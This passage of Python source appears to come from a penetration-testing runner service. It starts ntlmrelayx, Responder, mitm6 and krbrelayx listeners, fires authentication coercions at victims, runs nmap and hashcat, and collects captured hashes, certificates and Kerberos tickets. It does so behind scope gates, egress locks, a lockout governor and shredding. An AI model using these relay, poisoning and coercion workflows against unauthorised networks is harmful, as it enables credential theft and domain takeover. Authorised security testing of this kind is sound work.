        return [_address(req.dc_ip, "a certificate login needs the domain controller's address")]

    def _mssql_targets(req: mssql.MssqlRequest) -> list[str]:
        """The SQL Server is contacted; a coercion also points the server at a listener, so that
        address is checked too, as the standalone coercion's is."""
        targets = [_address(req.host, "the SQL Server operations need the host's address")]
        if req.operation is mssql.Operation.coerce:
            targets.append(_address(req.listener_ip or "", "a coercion needs the listener it points the server at"))
        return targets

    def _coerce_targets(req: relay.CoerceRequest) -> list[str]:
        """The victim is contacted; the listener is where it is made to talk, so both are checked."""
        return [_address(req.victim, "a coercion needs the victim"),
                _address(req.listener_ip, "a coercion needs the listener it points the victim at")]

    @app.post("/relay/start")
    async def relay_start(request: relay.RelayStartSpec) -> dict:
        """Bring up a persistent ntlmrelayx listener for a scenario, through the same gate as every
        job: an independent DENY floor on the relay target, then the egress lock and its route pin.
        It runs in a workspace of its own (the same environment policy as every tool), which is
        shredded when the session ends, and stays up until stopped. No secret is in its argv: a
        relay uses the victim's own authentication."""
        egress = await _gate(_relay_targets(request), request.action_class(), read=False, cap=False)
        if len([r for r in relays.values() if r["status"] == "listening"]) >= settings.max_parallel_jobs:
            raise HTTPException(429, "too many listeners running")
        mode = responder.mode_of(request.scenario.value)
        mitm6 = request.scenario is relay.Scenario.mitm6
        if mitm6 and any(str(r.get("scenario")) == relay.Scenario.mitm6.value and r["status"] == "listening"
                         for r in relays.values()):
            raise HTTPException(409, "an mitm6 poisoning session is already up: stop it first. Nothing was started.")
        if not mitm6 and (mode or any(responder.is_responder(str(r.get("scenario"))) and r["status"] == "listening"
                                      for r in relays.values())):
            taken = _responder_ports_taken(mode or "")
            if taken:
                raise HTTPException(409, taken + ". Nothing was started.")

        sid = f"relay-{uuid.uuid4().hex[:8]}"
        try:
            workdir = _workspace(sid, memory=True)
        except OSError as exc:
            raise HTTPException(507, f"could not create the listener's workspace: {exc}")
        if mode:
            # Responder runs from a copy of its own directory inside the workspace: it reads its
            # configuration, and writes its database and logs, next to its script. The copy holds
            # the session's whole configuration (who it may answer) and, later, every capture;
            # it is in memory and goes with the workspace.
            try:
                upstream = (responder.RESPONDER_TREE / "Responder.conf").read_text(encoding="utf-8")
                poison = mode == "poison"
                responder.stage(workdir / "responder", upstream, mode,
                                targets=request.targets if poison else None,
                                names=request.names if poison else None)
                argv = responder.build_argv(workdir / "responder", interface=egress["interface"], mode=mode,
                                            wpad=request.wpad)
            except (OSError, ValueError) as exc:
                _shred(workdir)
                raise HTTPException(507, f"Responder could not be prepared: {exc}") from exc
        elif mitm6:
            try:
                argv = relay.build_mitm6_argv(request, interface=egress["interface"])
            except ValueError as exc:
                _shred(workdir)
                raise HTTPException(409, str(exc)) from exc
        else:
            argv = relay.build_relay_argv(request, output_base=str(workdir / "loot"))
        try:
            proc = await asyncio.create_subprocess_exec(
                *argv,
                cwd=str(workdir),
                env=tool_env(workdir),
                start_new_session=True,
                stdin=asyncio.subprocess.DEVNULL, stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT,  # fold stderr in: impacket logs loot lines via logging
                limit=1024 * 1024,  # raise the reader's line limit; what still exceeds it is skipped
            )
        except OSError as exc:
            _shred(workdir)
            raise HTTPException(502, f"could not start listener: {exc}")
        rec = {
            "id": sid, "status": "listening", "scenario": request.scenario.value, "argv": argv,
            "workdir": str(workdir), "stdout": "", "note": "", "proc": proc,
            "started": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        }
        relays[sid] = rec
        task = asyncio.get_running_loop().create_task(_drain_relay(sid, proc))
        tasks.add(task)
        task.add_done_callback(tasks.discard)
        return {"id": sid, "status": "listening", "scenario": request.scenario.value,
                "listener_ip": request.listener_ip, "argv": argv}

    @app.post("/relay/krbrelayx")
    async def relay_start_krbrelayx(request: relay.KrbRelayStartRequest) -> dict:
        """Bring up krbrelayx in unconstrained-delegation export mode. It holds the delegating
        account's Kerberos key (SECRET): that key is in the argv only, the record keeps the masked
        command, and no key is returned. The DC and the listener address are gated; the listener's
        life is bounded by timeout_s (a GNU timeout), and relay_stop/kill-switch tears it down and
        reads the captured .ccache TGTs back."""
        spec = request.spec
        if spec.scenario is not relay.Scenario.krbrelayx:
            raise HTTPException(409, "this endpoint starts scenario krbrelayx only")
        egress = await _gate([_address(spec.relay_target, "krbrelayx needs the domain controller's address"),
                              _address(spec.listener_ip, "krbrelayx needs the listener's address")],
                             spec.action_class(), read=False, cap=False)
        if len([r for r in relays.values() if r["status"] == "listening"]) >= settings.max_parallel_jobs:
            raise HTTPException(429, "too many listeners running")
        taken = _responder_ports_taken("")
        if taken:
            raise HTTPException(409, taken + ". Nothing was started.")
        sid = f"relay-{uuid.uuid4().hex[:8]}"
        try:
            workdir = _workspace(sid, memory=True)
            loot = workdir / "loot"
            loot.mkdir(parents=True, exist_ok=True)
        except OSError as exc:
            raise HTTPException(507, f"could not create the listener's workspace: {exc}")
        argv = relay.build_krbrelayx_argv(request, output_base=str(loot))
        masked = relay.build_krbrelayx_argv(request, output_base=str(loot), mask=True)
        try:
            proc = await asyncio.create_subprocess_exec(
                *argv, cwd=str(workdir), env=tool_env(workdir), start_new_session=True,
                stdin=asyncio.subprocess.DEVNULL, stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT, limit=1024 * 1024,
            )
        except OSError as exc:
            _shred(workdir)
            raise HTTPException(502, f"could not start listener: {exc}")
        rec = {
            "id": sid, "status": "listening", "scenario": spec.scenario.value, "argv": masked,
            "workdir": str(workdir), "stdout": "", "note": "", "proc": proc,
            "started": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        }
        relays[sid] = rec
        task = asyncio.get_running_loop().create_task(_drain_relay(sid, proc))
        tasks.add(task)
        task.add_done_callback(tasks.discard)
        return {"id": sid, "status": "listening", "scenario": spec.scenario.value,
                "listener_ip": spec.listener_ip, "timeout_s": spec.timeout_s}

    @app.get("/relay/{sid}")
    async def relay_get(sid: str) -> dict:
        rec = relays.get(sid)
        if rec is None:
            raise HTTPException(404, "unknown relay session")
        return _relay_safe_status(rec)

    @app.post("/relay/{sid}/coerce")
    async def relay_coerce(sid: str, request: relay.CoerceRequest) -> dict:
        """Fire one coercion at a victim to drive it to this listener. A SEPARATE intrusive act at a
        SEPARATE target: the core re-gated the victim against CURRENT scope before dispatching; the
        runner enforces only the hard DENY on the victim, plus the egress lock. The triggering secret
        is in the argv (masked in what we return), never stored."""
        rec = relays.get(sid)
        if rec is None or rec["status"] != "listening":
            raise HTTPException(409, "no live listener for this session")
        egress = await _gate(_coerce_targets(request), request.action_class(), read=False, cap=False)
        login = _login(request)

        job = {"id": f"coerce-{uuid.uuid4().hex[:8]}", "status": "running", "stderr": "", "returncode": None}
        try:
            workdir = _workspace(job["id"])
        except OSError as exc:
            raise HTTPException(507, f"could not create the coercion's workspace: {exc}")
        out = None

        async def fire(job: dict, workdir: Path) -> None:
            nonlocal out
            out = await _exec(job, relay.build_coerce_argv(request), workdir=workdir)

        try:
            # A coercion that logs in is not a job of the job table, and passes the same governor.
            if login is None:
                await fire(job, workdir)
            else:
                await _governed(login, fire, set(egress.get("_targets") or ()), "coerce")(job, workdir)
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
        if out is None and str(job.get("stderr") or "").startswith("lockout governor"):
            raise HTTPException(409, job["stderr"])
        if out is None:
            raise HTTPException(502, f"coercion did not run: {job.get('stderr') or 'failed to start'}")
        result = relay.parse_coerce(out)
        return {"sent": True, "returncode": job["returncode"],
                "argv": relay.build_coerce_argv(request, mask=True), **result}

    @app.post("/relay/{sid}/stop")
    async def relay_stop(sid: str) -> dict:
        """Tear the listener down and hand back everything it produced (hashes, PFX bytes base64'd,
        and the parsed stdout outcome) for the core to ingest, then SHRED the workspace. Called per
        session by a normal stop AND by the kill switch; safe to call on an already-stopped session."""
        rec = relays.get(sid)
        if rec is None:
            raise HTTPException(404, "unknown relay session")
        proc = rec.pop("proc", None)
        if rec["status"] == "listening":
            rec["status"] = "stopping"  # keep _drain_relay from flagging the kill as an unexpected exit
        if proc is not None:
            kill_process_group(proc)
            with contextlib.suppress(Exception):
                await proc.wait()
        workdir = Path(rec["workdir"])
        try:
            if responder.is_responder(str(rec.get("scenario"))) and workdir.exists():
                # what Responder heard and captured is in the copy's database: read it whole and
                # hand it to the core; the copy itself goes with the workspace, below
                payload = {"responder": responder.read_session(workdir / "responder")}
            elif rec.get("scenario") == "krbrelayx" and workdir.exists():
                payload = _relay_krb_collect(rec)
            else:
                payload = _relay_collect(rec) if workdir.exists() else {
                    "hashes": [], "pfx": {}, "outcome": relay.parse_relay_outcome(rec["stdout"])}
                if responder.is_responder(str(rec.get("scenario"))):
                    payload = {"responder": {"requests": [], "captures": []}}
        except Exception as exc:
            # The listener is down and the workspace goes below either way. What it relayed is then
            # lost to the depot: say so in the payload instead of failing the request, so that the
            # core closes the session AND warns the operator, rather than either leaving the session
            # looking live or reporting a clean stop with nothing stored.
            payload = {"hashes": [], "pfx": {},
                       "lost": f"the runner could not read the listener's loot back ({type(exc).__name__})"}
            if responder.is_responder(str(rec.get("scenario"))):
                payload["responder"] = {"requests": [], "captures": []}
        finally:
            _shred(workdir)                       # wipe cleartext loot even on a collect error
            if rec["status"] != "failed":
                rec["status"] = "stopped"
            rec["stdout"] = ""                    # drop the in-RAM buffer (it held secrets)
        return payload

    @app.post("/jobs")
    async def create_job(request: nmap.NmapRequest) -> dict:
        # The same gate as every other job. The egress lock matters twice for a scan: the firewall
        # must be in place, the adapter usable and every target routed through it, or the packets
        # the lock drops would read as "host down".
        egress = await _gate(request.targets, nmap.ACTION_CLASS, read=True)
        interface = egress["interface"]

        job_id = uuid.uuid4().hex[:12]
        # XML goes to a file so that nmap's standard output is free for its running commentary
        output = (Path(tempfile.gettempdir()) / f"th-{job_id}.xml").as_posix()
        matched = set(egress.get("_matched_interfaces") or (interface,))
        on_pivot = any(dev != interface for dev in matched)
        argv = nmap.build_argv(request, output=output, unprivileged=on_pivot)
        if on_pivot:
            argv[1:1] = [*nmap.live_flags(request)]
        else:
            argv[1:1] = ["-e", interface, *nmap.live_flags(request)]  # raw packets too leave by the selected adapter only
        job = {
            "id": job_id,
            "status": "running",
            "argv": argv,
            "output": output,
            "live": nmap.new_live(),
            "stdout": "",
            "stderr": "",
            "returncode": None,
            "started": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        }
        jobs[job["id"]] = job
        task = asyncio.get_running_loop().create_task(run(job, argv, egress))
        tasks.add(task)
        task.add_done_callback(tasks.discard)
        return {"id": job["id"], "argv": argv}

    @app.get("/jobs/{job_id}")
    async def get_job(job_id: str) -> dict:
        job = jobs.get(job_id)
        if job is None:
            raise HTTPException(404, "unknown job")
        job["polled"] = time.monotonic()  # when the core last asked: the crack job's watchdog reads it
        view = {k: v for k, v in job.items() if k != "_sealed"}
        # Never publish "done" while post-exec gate() verification, lockout acceptance, or
        # workspace/hold finalization is still in flight.
        if view.get("status") == "done" and not job.get("_sealed"):
            view["status"] = "running"
        return view

    @app.get("/jobs/{job_id}/files/{file_id}")
    async def get_job_file(job_id: str, file_id: str):
        """One file the job holds, as its bytes: a mebibyte at a time from the disk, never read
        whole. Served for a job this runner ran that ended done, and for a file the job's tool
        wrote into its hold, and for nothing else (404). The size and the digest the tool wrote
        down for it ride the headers, for the core to check what it seals against."""
        job = jobs.get(job_id)
        hold = holds.get(job_id)
        if job is None or hold is None or job["status"] != "done" or not job.get("_sealed") or file_id not in hold["files"]:
            raise HTTPException(404, "no such file for this job")
        kept = hold["files"][file_id]
        try:
            size = kept["path"].stat().st_size
        except OSError as exc:
            raise HTTPException(404, "the file is not where the job put it") from exc
        if size != kept["size"]:
            raise HTTPException(404, "the file is not the size the job wrote down for it")
        def chunks():
            hold["reading"] += 1
            try:
                with open(kept["path"], "rb", buffering=0) as handle:
                    while True:
                        data = handle.read(FILE_CHUNK)
                        if not data:
                            return
                        yield data
            finally:
                hold["reading"] -= 1          # a stream cut off anywhere lets the hold go

        return StreamingResponse(chunks(), media_type="application/octet-stream", headers={
            "Content-Length": str(size), "X-TH-Size": str(size), "X-TH-Sha256": kept["sha256"]})

    @app.post("/jobs/{job_id}/files/release")
    async def release_job_files(job_id: str) -> dict:
        """The core has the job's files (or gives up on them): the hold is struck off at once and
        shredded behind this answer. A job that holds nothing answers zero; a directory left under
        FILE_HOLD_DIR in that job's name, from a runner's earlier life, is shredded too."""
        if not _JOB_ID.match(job_id):
            raise HTTPException(404, "no such job")
        released = _release(job_id)
        leftover = FILE_HOLD_DIR / job_id
        if not released and leftover.is_dir():
            _shred_behind(leftover, lambda: 0)
        return {"released": released}

    @app.post("/jobs/{job_id}/cancel")
    async def cancel_job(job_id: str) -> dict:
        if jobs.get(job_id) is None:
            raise HTTPException(404, "unknown job")
        proc = procs.get(job_id)
        if proc is None:
            if job_id in waiting and jobs[job_id]["status"] == "running":
                jobs[job_id]["status"] = "cancelled"  # it has sent nothing; it will not start
            return {"killed": 0}
        jobs[job_id]["status"] = "cancelled"
        kill_process_group(proc)
        return {"killed": 1}

    @app.post("/cancel")
    async def cancel() -> dict:
        killed = 0
        for job_id in list(waiting):
            if job_id in jobs and jobs[job_id]["status"] == "running":
                jobs[job_id]["status"] = "cancelled"
        for job_id, proc in list(procs.items()):
            if job_id in jobs:
                jobs[job_id]["status"] = "cancelled"
            with contextlib.suppress(Exception):
                kill_process_group(proc)
                killed += 1
        # Live relay listeners are persistent and must die too: an idle listener left up is a live
        # backdoor on the target network. Shred each one's loot dir as it goes.
        for sid, rec in list(relays.items()):
            if rec["status"] in ("listening", "stopping"):
                rec["status"] = "cancelled"
                proc = rec.pop("proc", None)
                if proc is not None:
                    with contextlib.suppress(Exception):
                        kill_process_group(proc)
                        killed += 1
                with contextlib.suppress(Exception):
                    _shred(Path(rec["workdir"]))
                rec["stdout"] = ""
        return {"killed": killed}

    @app.get("/lockout")
    async def lockout_state() -> dict:
        """Whether the ledger can be read and has been told what went before."""
        try:
            return {"readable": True, "seeded": governor.ledger.seeded()}
        except lockout.LockoutError as exc:
            return {"readable": False, "seeded": False, "problem": str(exc)}

    @app.post("/lockout/seed")
    async def lockout_seed(seed: LedgerSeed) -> dict:
        """Add the logins the evidence log has on record. It only adds: nothing a caller sends
        here can lower a count or let a login through that the ledger would refuse."""
        try:
            return {"added": governor.ledger.seed(seed.records, complete=seed.complete),
                    "seeded": governor.ledger.seeded()}
        except lockout.LockoutError as exc:
            raise HTTPException(409, f"lockout governor: {exc}") from None

    @app.get("/info")
    async def info() -> dict:
        load = _load
        version = (await _capture("nmap", "--version")).strip().splitlines()
        hashcat = (await _capture("hashcat", "--version")).strip().splitlines()
        addresses = load(await _capture("ip", "-j", "addr"))
        routes = load(await _capture("ip", "-j", "route"))
        return {
            "tools": {"nmap": version[0] if version else "not found",
                      "hashcat": hashcat[0] if hashcat else "not found"},
            "wordlists": cracker.wordlists(),
            "interfaces": [
                {
                    "name": i.get("ifname"),
                    "state": i.get("operstate"),
                    "addresses": [
                        f"{a.get('local')}/{a.get('prefixlen')}" for a in i.get("addr_info", [])
                    ],
                }
                for i in addresses
                if i.get("ifname") != "lo"
            ],
            "routes": [
                {"dst": r.get("dst"), "dev": r.get("dev"), "gateway": r.get("gateway")}
                for r in routes
            ],
            "running_jobs": sum(1 for j in jobs.values() if j["status"] == "running"),
            "egress": await gate(),
        }

    return app
